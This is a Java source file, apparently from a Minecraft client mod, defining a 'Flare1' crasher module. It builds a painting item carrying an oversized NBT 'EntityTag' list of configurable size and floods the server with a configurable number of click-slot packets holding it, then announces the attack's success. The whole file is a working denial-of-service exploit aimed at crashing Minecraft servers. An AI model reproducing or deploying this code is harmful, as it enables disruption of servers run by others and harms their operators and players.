package us.whitedev.crashers.impl;

import it.unimi.dsi.fastutil.ints.Int2ObjectMap;
import it.unimi.dsi.fastutil.ints.Int2ObjectOpenHashMap;
import net.minecraft.item.ItemStack;
import net.minecraft.item.Items;
import net.minecraft.nbt.NbtCompound;
import net.minecraft.nbt.NbtList;
import net.minecraft.network.packet.c2s.play.ClickSlotC2SPacket;
import net.minecraft.screen.slot.SlotActionType;
import us.whitedev.crashers.Crasher;
import us.whitedev.helpers.PacketHelper;
import us.whitedev.utils.OptionType;
import us.whitedev.utils.OptionUtil;

import java.util.List;

public class Flare1 implements Crasher {
    private static final String METHOD_NAME = "Flare1";
    private boolean enabled = false;

    @Override
    public void onMethod(String[] args) {
        int packets = Integer.parseInt(args[2]);
        int size = Integer.parseInt(args[3]);
        setEnabled(true);
        msgHelper.sendMessage("Starting crashing with &f" + getName(), true);

        Int2ObjectMap<ItemStack> itemMap = new Int2ObjectOpenHashMap<>();
        ItemStack itemStack = new ItemStack(Items.PAINTING);
        itemStack.setNbt(getNBTComponents(size));

        for (int i = 0; i < packets; i++)
            PacketHelper.send(new ClickSlotC2SPacket(0, 0, 1, 1, SlotActionType.PICKUP, itemStack, itemMap));

        setEnabled(false);
        msgHelper.sendMessage("Attack &asuccessful &7finished!", true);
    }

    private NbtCompound getNBTComponents(int size) {
        NbtList entityTag = new NbtList();
        NbtCompound guwno = new NbtCompound();
        for (int i = 0; i < size; i++) entityTag.add(guwno);
        NbtCompound tag = new NbtCompound();
        tag.put("EntityTag", entityTag);
        return tag;
    }

    @Override public String getName() { return METHOD_NAME; }
    @Override public boolean getEnabled() { return enabled; }
    @Override public void setEnabled(boolean bool) { this.enabled = bool; }
    @Override public String getArgsUsage() { return "packets[100], power[10], type[default]"; }
    @Override public String getDescription() { return "Basic NBT Crasher"; }
    @Override public List<OptionUtil> getOptions() {
        return List.of(new OptionUtil("Packets", OptionType.INTEGER), new OptionUtil("Size", OptionType.INTEGER));
    }
}
